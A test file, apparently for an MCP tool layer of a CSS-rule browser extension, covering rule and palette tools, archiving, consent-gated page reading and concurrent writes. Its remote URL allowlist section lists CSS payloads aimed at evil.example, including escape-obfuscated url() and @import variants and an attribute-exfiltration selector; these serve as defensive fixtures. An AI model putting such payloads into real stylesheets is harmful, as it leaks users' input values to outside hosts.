import { afterEach, beforeEach, describe, expect, it, vi } from "vitest";
import { MCP_ACCESS_KEY, PALETTES_STORAGE_KEY, STORAGE_KEY } from "@/config";
import { callMcpTool, MCP_TOOLS } from "@/lib/mcp-tools";
import type { McpToolDeps } from "@/lib/mcp-tools";
import type { PageRequest, PageResponse } from "@/lib/page-inspect";
import { saveRule, updateRule as uiUpdateRule } from "@/services/storageService";
import { savePalette } from "@/services/paletteService";
import type { CSSRule } from "@/types/rule";
import type { Palette } from "@/types/palette";

type Store = Record<string, unknown>;
type View = Record<string, unknown> & { id: string; name: string };

/** An in-memory chrome.storage.local. Reads and writes yield to the event loop, as Chrome's do, so unlocked writes would interleave. */
function setup(initial: Store = {}) {
  const state = { store: structuredClone(initial), writes: 0 };
  const tick = () => new Promise((resolve) => setTimeout(resolve, 0));
  vi.stubGlobal("chrome", {
    storage: {
      local: {
        get: async (key: string) => {
          await tick();
          return key in state.store ? { [key]: structuredClone(state.store[key]) } : {};
        },
        set: async (items: Store) => {
          await tick();
          state.writes++;
          Object.assign(state.store, structuredClone(items));
        },
      },
    },
  });
  const pageRequests: PageRequest[] = [];
  let pageResponse: PageResponse = { ok: false, error: "No page." };
  const deps: McpToolDeps = {
    readPage: async (request) => {
      pageRequests.push(request);
      return pageResponse;
    },
  };
  const call = async (name: string, args: unknown) => {
    const result = await callMcpTool(name, args, deps);
    return { ...result, data: result.structuredContent as Record<string, unknown>, text: result.content[0].text };
  };
  return {
    state,
    call,
    pageRequests,
    setPage: (response: PageResponse) => { pageResponse = response; },
    rules: () => (state.store[STORAGE_KEY] ?? []) as CSSRule[],
    palettes: () => (state.store[PALETTES_STORAGE_KEY] ?? []) as Palette[],
  };
}

function rule(overrides: Partial<CSSRule>): CSSRule {
  return { id: crypto.randomUUID(), name: "Rule", domain: "example.com", css: "body{}", enabled: true, isArchived: false, createdAt: 1, updatedAt: 1, ...overrides };
}

function palette(overrides: Partial<Palette>): Palette {
  return {
    id: crypto.randomUUID(), name: "Palette", domain: "example.com", enabled: true, activeVariantId: "v1",
    variants: [{ id: "v1", name: "Light", css: ":root{--bg:#fff}" }], isArchived: false, createdAt: 1, updatedAt: 1, ...overrides,
  };
}

beforeEach(() => vi.useRealTimers());
afterEach(() => vi.unstubAllGlobals());

describe("tool list", () => {
  it("publishes exactly the planned tools with access hints", () => {
    const hints = Object.fromEntries(MCP_TOOLS.map((tool) => [tool.name, tool.annotations]));
    expect(Object.keys(hints)).toEqual([
      "list_rules", "get_rule", "create_rule", "update_rule",
      "list_palettes", "get_palette", "create_palette", "update_palette",
      "archive_items", "restore_items", "delete_archived_items",
      "inspect_page", "get_element_styles",
    ]);
    for (const name of ["list_rules", "get_rule", "list_palettes", "get_palette", "inspect_page", "get_element_styles"]) {
      expect(hints[name]).toEqual({ readOnlyHint: true });
    }
    for (const name of ["update_rule", "update_palette", "delete_archived_items"]) {
      expect(hints[name]).toMatchObject({ readOnlyHint: false, destructiveHint: true });
    }
    for (const name of ["create_rule", "create_palette", "archive_items", "restore_items"]) {
      expect(hints[name]).toMatchObject({ readOnlyHint: false, destructiveHint: false });
    }
    const create = MCP_TOOLS.find((tool) => tool.name === "create_rule")!.inputSchema as { required: string[]; additionalProperties: boolean; properties: Record<string, { default?: unknown; description?: string }> };
    expect(create.required).toEqual(["name", "domain", "css"]);
    expect(create.additionalProperties).toBe(false);
    expect(create.properties.enabled.default).toBe(true);
    expect(Object.values(create.properties).every((property) => property.description)).toBe(true);
    const inspect = MCP_TOOLS.find((tool) => tool.name === "inspect_page")!.inputSchema as { properties: Record<string, { default?: unknown }> };
    expect(inspect.properties.depth.default).toBe(6);
  });

  it("rejects unknown tools and misspelled arguments", async () => {
    const { call, state } = setup();
    expect((await call("drop_everything", {})).text).toMatch(/Unknown tool/);
    expect((await call("create_rule", { name: "A", domain: "a.com", css: "", enable: false })).text).toMatch(/Invalid arguments\..*enable/);
    expect(state.writes).toBe(0);
  });
});

describe("rules", () => {
  it("creates, lists by site, reads and updates rules", async () => {
    const { call, rules } = setup({
      [STORAGE_KEY]: [
        rule({ id: "all", name: "Everywhere", domain: "*" }),
        rule({ id: "regex", name: "Docs regex", domain: String.raw`regex:^docs\.` }),
        rule({ id: "other", name: "Other", domain: "other.com" }),
        rule({ id: "old", name: "Old", domain: "example.com", isArchived: true }),
      ],
    });
    const created = await call("create_rule", { name: "  Dark example ", domain: " example.com ", css: "body { color: red }" });
    expect(created.isError).toBeUndefined();
    const saved = created.data.rule as View;
    expect(saved).toMatchObject({ name: "Dark example", domain: "example.com", css: "body { color: red }", enabled: true, archived: false });
    expect(rules().at(-1)).toMatchObject({ id: saved.id, name: "Dark example", isArchived: false });

    const forSite = (await call("list_rules", { site: "https://docs.example.com/page?x=1" })).data.rules as View[];
    expect(forSite.map((item) => item.name)).toEqual(["Everywhere", "Docs regex", "Dark example"]);
    expect(forSite[2]).toMatchObject({ cssLength: 19 });
    expect(forSite[2].css).toBeUndefined();
    expect(((await call("list_rules", { archived: true })).data.rules as View[]).map((item) => item.id)).toEqual(["old"]);

    expect(((await call("get_rule", { id: `  ${saved.id.toUpperCase()} ` })).data.rule as View).css).toBe("body { color: red }");
    expect((await call("get_rule", { id: "missing" })).text).toMatch(/Use list_rules to find current IDs/);

    const updated = await call("update_rule", { id: saved.id, enabled: false });
    expect(updated.data.rule).toMatchObject({ name: "Dark example", css: "body { color: red }", enabled: false });
    expect((await call("update_rule", { id: "old", name: "Revived" })).text).toMatch(/archived\. Use restore_items/);
  });

  it("refuses names and domain patterns the UI would refuse, saving nothing", async () => {
    const { call, state } = setup();
    expect((await call("create_rule", { name: " ", domain: "a.com", css: "" })).text).toMatch(/name: Enter a name/);
    const regex = await call("create_rule", { name: "Bad", domain: "regex:(unclosed", css: "" });
    expect(regex.isError).toBe(true);
    expect(regex.text).toMatch(/domain: The regular expression doesn't compile/);
    expect((await call("create_rule", { name: "Bad", domain: "regex:", css: "" })).text).toMatch(/Add a regular expression/);
    expect((await call("create_rule", { name: "Bad", domain: "   ", css: "" })).text).toMatch(/domain: Enter a hostname/);
    expect(state.writes).toBe(0);
  });
});

describe("palettes", () => {
  it("creates palettes, picks the active variant and keeps variant IDs by name", async () => {
    const { call, palettes } = setup();
    const created = await call("create_palette", {
      name: "Theme", domain: "example.com", activeVariant: "dark",
      variants: [{ name: "Light", css: ":root{--bg:#fff}" }, { name: "Dark", css: ":root{--bg:#000}" }],
    });
    expect(created.data.palette).toMatchObject({ activeVariant: "Dark", variants: [{ name: "Light" }, { name: "Dark" }] });
    const id = (created.data.palette as View).id;
    const before = palettes()[0];
    expect(before.activeVariantId).toBe(before.variants[1].id);

    expect(((await call("list_palettes", { site: "www.example.com" })).data.palettes as View[])[0]).toMatchObject({ variants: ["Light", "Dark"], activeVariant: "Dark" });

    await call("update_palette", { id, variants: [{ name: " dark ", css: ":root{--bg:#111}" }, { name: "Sepia", css: ":root{--bg:#f4ecd8}" }] });
    const after = palettes()[0];
    expect(after.variants[0].id).toBe(before.variants[1].id);
    expect(after.variants[0].css).toBe(":root{--bg:#111}");
    expect([before.variants[0].id, before.variants[1].id]).not.toContain(after.variants[1].id);
    expect(after.activeVariantId).toBe(after.variants[0].id);

    const switched = await call("update_palette", { id, activeVariant: "SEPIA" });
    expect(switched.data.palette).toMatchObject({ activeVariant: "Sepia" });
    expect(palettes()[0].activeVariantId).toBe(after.variants[1].id);

    expect((await call("update_palette", { id, activeVariant: "Nope" })).text).toMatch(/No variant is named "Nope"/);
    expect((await call("get_palette", { id })).data.palette).toMatchObject({ variants: [{ name: "dark", css: ":root{--bg:#111}" }, { name: "Sepia" }] });
  });

  it("refuses duplicate and missing variants", async () => {
    const { call, state } = setup();
    expect((await call("create_palette", { name: "P", domain: "*", variants: [] })).text).toMatch(/at least one variant/);
    expect((await call("create_palette", { name: "P", domain: "*", variants: [{ name: "A", css: "" }, { name: " a", css: "" }] })).text)
      .toMatch(/variants\.1\.name: Give each variant a different name/);
    expect(state.writes).toBe(0);
  });
});

describe("archive, restore and delete", () => {
  it("archives and restores rules and palettes together; restored items are off", async () => {
    const { call, rules, palettes } = setup({
      [STORAGE_KEY]: [rule({ id: "r1", name: "Rule one" })],
      [PALETTES_STORAGE_KEY]: [palette({ id: "p1", name: "Palette one" })],
    });
    const archived = await call("archive_items", { ids: ["R1", "p1", "ghost"] });
    expect(archived.data).toMatchObject({ archived: [{ id: "r1", type: "rule" }, { id: "p1", type: "palette" }], notFound: ["ghost"] });
    expect(rules()[0].isArchived).toBe(true);
    expect(palettes()[0]).toMatchObject({ isArchived: true, enabled: false });

    const restored = await call("restore_items", { ids: ["r1", "p1"] });
    expect(restored.data.restored).toEqual([{ id: "r1", type: "rule", name: "Rule one" }, { id: "p1", type: "palette", name: "Palette one" }]);
    expect(rules()[0]).toMatchObject({ isArchived: false, enabled: false });
    expect(palettes()[0]).toMatchObject({ isArchived: false, enabled: false });
  });

  it("delete refuses active items and leaves storage unchanged", async () => {
    const { call, state } = setup({
      [STORAGE_KEY]: [rule({ id: "active", name: "Active rule" }), rule({ id: "gone", name: "Archived rule", isArchived: true })],
      [PALETTES_STORAGE_KEY]: [palette({ id: "p-gone", isArchived: true })],
    });
    const snapshot = structuredClone(state.store);
    const refused = await call("delete_archived_items", { ids: ["gone", "active", "p-gone"] });
    expect(refused.isError).toBe(true);
    expect(refused.text).toMatch(/Nothing was deleted.*"Active rule" \(rule, active\).*archive_items/);
    expect(state.store).toEqual(snapshot);
    expect(state.writes).toBe(0);

    const deleted = await call("delete_archived_items", { ids: ["gone", "p-gone"] });
    expect(deleted.data.deleted).toEqual([{ id: "gone", type: "rule", name: "Archived rule" }, { id: "p-gone", type: "palette", name: "Palette" }]);
    expect((state.store[STORAGE_KEY] as CSSRule[]).map((item) => item.id)).toEqual(["active"]);
    expect(state.store[PALETTES_STORAGE_KEY]).toEqual([]);
    expect((await call("delete_archived_items", { ids: ["ghost"] })).text).toMatch(/No rules or palettes have these IDs/);
  });
});

describe("remote URL allowlist", () => {
  const refused: [string, string, string][] = [
    ["unquoted url()", "body { background: url(https://evil.example/a.png) }", "evil.example"],
    ["double-quoted url()", 'body { background: url("https://evil.example/a.png") }', "evil.example"],
    ["single-quoted url()", "body { background: url( 'https://evil.example/a.png' ) }", "evil.example"],
    ["uppercase URL()", "body { background: URL(HTTPS://EVIL.EXAMPLE/a.png) }", "evil.example"],
    ["@import string", '@import "https://evil.example/x.css";', "evil.example"],
    ["@import single-quoted string", "@import 'https://evil.example/x.css';", "evil.example"],
    ["@import url()", "@import url(https://evil.example/x.css);", "evil.example"],
    ["@import after a comment", '@import /* hi */ "https://evil.example/x.css";', "evil.example"],
    ["image-set() string", 'div { background-image: image-set("https://evil.example/a.png" 1x, "b.png" 2x) }', "evil.example"],
    ["-webkit-image-set() url()", "div { background-image: -webkit-image-set(url(//evil.example/a.png) 1x) }", "evil.example"],
    ["protocol-relative //host", "div { background: url(//evil.example/a.png) }", "evil.example"],
    ["hex-escaped host", String.raw`div { background: url(https://\65 vil.example/a.png) }`, "evil.example"],
    ["escaped function name", String.raw`div { background: \75 rl(https://evil.example/a.png) }`, "evil.example"],
    ["escaped slashes", String.raw`div { background: url(\2f\2f evil.example/a.png) }`, "evil.example"],
    ["escaped @import", String.raw`@\69mport "https://evil.example/x.css";`, "evil.example"],
    ["backslashes as slashes", String.raw`div { background: url("\\\\evil.example/a.png") }`, "evil.example"],
    ["scheme without slashes", "div { background: url(https:evil.example/a.png) }", "evil.example"],
    ["subdomain of an allowed host", "div { background: url(https://x.fonts.gstatic.com/a.woff2) }", "x.fonts.gstatic.com"],
    ["escaped quote hiding a later image-set() string", String.raw`div { background-image: image-set("x\")" 1x, "https://evil.example/a.png" 2x) }`, "evil.example"],
    ["src() function", 'div { background-image: src("https://evil.example/a.png") }', "evil.example"],
    ["attribute exfiltration", 'input[value^="a"] { background: url(https://evil.example/?t=a) }', "evil.example"],
  ];

  it.each(refused)("refuses %s, names the host and saves nothing", async (_label, css, host) => {
    const { call, state } = setup();
    const result = await call("create_rule", { name: "Remote", domain: "example.com", css });
    expect(result.isError).toBe(true);
    expect(result.text).toContain(`Nothing was saved`);
    expect(result.text).toContain(`allowed: ${host}.`);
    expect(state.writes).toBe(0);
  });

  const allowed: [string, string][] = [
    ["Google Fonts @import url()", "@import url(https://fonts.googleapis.com/css2?family=Inter&display=swap);"],
    ["Google Fonts files", '@font-face { font-family: X; src: url("https://fonts.gstatic.com/s/x.woff2") format("woff2") }'],
    ["relative path", "div { background: url(img/a.png) }"],
    ["root-relative path", "div { background: url('/a.png') }"],
    ["parent path", 'div { background: url("../a.svg") }'],
    ["data: URL", "div { background: url(data:image/png;base64,iVBORw0KGgo=) }"],
    ["#fragment", "svg { filter: url(#blur) }"],
    ["image-set() of relative files", 'div { background-image: image-set("a.png" type("image/png") 1x, url(b.png) 2x) }'],
    ["no URLs", "body { color: red }"],
  ];

  it.each(allowed)("saves %s", async (_label, css) => {
    const { call, rules } = setup();
    const result = await call("create_rule", { name: "Ok", domain: "example.com", css });
    expect(result.text).not.toMatch(/Nothing was saved/);
    expect(rules()[0].css).toBe(css);
  });

  it("uses the user's allowlist and checks every palette variant", async () => {
    const { call, state } = setup({ [MCP_ACCESS_KEY]: { pageAccess: false, allowedHosts: ["cdn.example.com"] } });
    expect((await call("create_rule", { name: "Cdn", domain: "*", css: "a { background: url(https://CDN.example.com/a.png) }" })).isError).toBeUndefined();
    const writes = state.writes;
    const fonts = await call("create_rule", { name: "Fonts", domain: "*", css: "@import url(https://fonts.googleapis.com/css2);" });
    expect(fonts.text).toMatch(/hosts the user hasn't allowed: fonts\.googleapis\.com\./);
    const variant = await call("create_palette", { name: "P", domain: "*", variants: [{ name: "A", css: "" }, { name: "B", css: "a{background:url(https://evil.example/x)}" }] });
    expect(variant.text).toMatch(/evil\.example/);
    expect(state.writes).toBe(writes);
  });

  it("checks CSS only when an update sends it", async () => {
    const { call, rules, palettes } = setup({
      [STORAGE_KEY]: [rule({ id: "mine", css: "body { background: url(https://user-chosen.example/bg.png) }" })],
      [PALETTES_STORAGE_KEY]: [palette({ id: "pal", variants: [{ id: "v1", name: "Light", css: "a{background:url(https://user-chosen.example/x)}" }] })],
    });
    expect((await call("update_rule", { id: "mine", enabled: false, name: "Renamed" })).isError).toBeUndefined();
    expect(rules()[0]).toMatchObject({ enabled: false, name: "Renamed" });
    expect((await call("update_palette", { id: "pal", enabled: false })).isError).toBeUndefined();
    const refused = await call("update_rule", { id: "mine", css: "body { background: url(https://user-chosen.example/bg.png) }" });
    expect(refused.text).toMatch(/user-chosen\.example/);
    expect((await call("update_palette", { id: "pal", variants: [{ name: "Light", css: "a{background:url(//evil.example/x)}" }] })).text).toMatch(/evil\.example/);
    expect(palettes()[0].variants[0].css).toContain("user-chosen.example");
  });
});

describe("page tools", () => {
  const outline: PageResponse = {
    ok: true, url: "https://docs.example.com/guide", title: "Guide",
    result: { outline: { tag: "body", children: [{ tag: "main", id: "content" }] }, nodes: 2, truncated: false },
  };

  it("refuse to read the page while page access is off", async () => {
    const { call, pageRequests } = setup();
    for (const [name, args] of [["inspect_page", {}], ["get_element_styles", { selector: "body" }]] as const) {
      const result = await call(name, args);
      expect(result.isError).toBe(true);
      expect(result.text).toMatch(/Page reading is turned off\. Ask the user to turn on "Let agents read the current page"/);
    }
    expect(pageRequests).toEqual([]);
  });

  it("inspect_page returns the page, its outline and the items that match it", async () => {
    const { call, pageRequests, setPage } = setup({
      [MCP_ACCESS_KEY]: { pageAccess: true },
      [STORAGE_KEY]: [rule({ id: "r1", domain: "example.com" }), rule({ id: "r2", domain: "other.com" }), rule({ id: "r3", domain: "*", isArchived: true })],
      [PALETTES_STORAGE_KEY]: [palette({ id: "p1", domain: "docs.example.com" })],
    });
    setPage(outline);
    const result = await call("inspect_page", { selector: "main" });
    expect(pageRequests).toEqual([{ kind: "outline", selector: "main", depth: 6 }]);
    expect(result.data).toMatchObject({
      url: "https://docs.example.com/guide", hostname: "docs.example.com", title: "Guide", truncated: false,
      matchingRules: [{ id: "r1", enabled: true }],
      matchingPalettes: [{ id: "p1", activeVariant: "Light" }],
      outline: { tag: "body", children: [{ tag: "main", id: "content" }] },
    });

    setPage({ ok: false, error: "No element matches the selector #nope." });
    expect((await call("inspect_page", { selector: "#nope" })).text).toBe("No element matches the selector #nope.");
    expect((await call("inspect_page", { depth: 99 })).text).toMatch(/Invalid arguments\. depth/);
  });

  it("get_element_styles passes its defaults to the page", async () => {
    const { call, pageRequests, setPage } = setup({ [MCP_ACCESS_KEY]: { pageAccess: true } });
    setPage({ ok: true, url: "https://example.com/", title: "", result: { matched: 1, elements: [{ tag: "h1", styles: { color: "rgb(255, 0, 0)" } }], truncated: false } });
    const result = await call("get_element_styles", { selector: "h1", properties: ["color"] });
    expect(pageRequests).toEqual([{ kind: "styles", selector: "h1", properties: ["color"], limit: 5 }]);
    expect(result.data).toMatchObject({ matched: 1, elements: [{ tag: "h1", styles: { color: "rgb(255, 0, 0)" } }] });
  });
});

describe("locked writes", () => {
  it("keeps both an MCP write and a UI save made at the same time", async () => {
    const { call, rules, palettes } = setup({ [STORAGE_KEY]: [rule({ id: "ui", name: "UI rule" })] });
    await Promise.all([
      call("create_rule", { name: "Agent rule", domain: "a.com", css: "" }),
      saveRule({ name: "New UI rule", domain: "b.com", css: "", enabled: true }),
      uiUpdateRule("ui", { css: "h1 { color: red }" }),
      call("archive_items", { ids: ["ui"] }),
      call("create_palette", { name: "Agent palette", domain: "*", variants: [{ name: "A", css: "" }] }),
      savePalette({ name: "UI palette", domain: "*", enabled: true, activeVariantId: null, variants: [] }),
    ]);
    expect(rules().map((item) => item.name).sort()).toEqual(["Agent rule", "New UI rule", "UI rule"]);
    expect(rules().find((item) => item.id === "ui")).toMatchObject({ css: "h1 { color: red }", isArchived: true });
    expect(palettes().map((item) => item.name).sort()).toEqual(["Agent palette", "UI palette"]);
  });
});
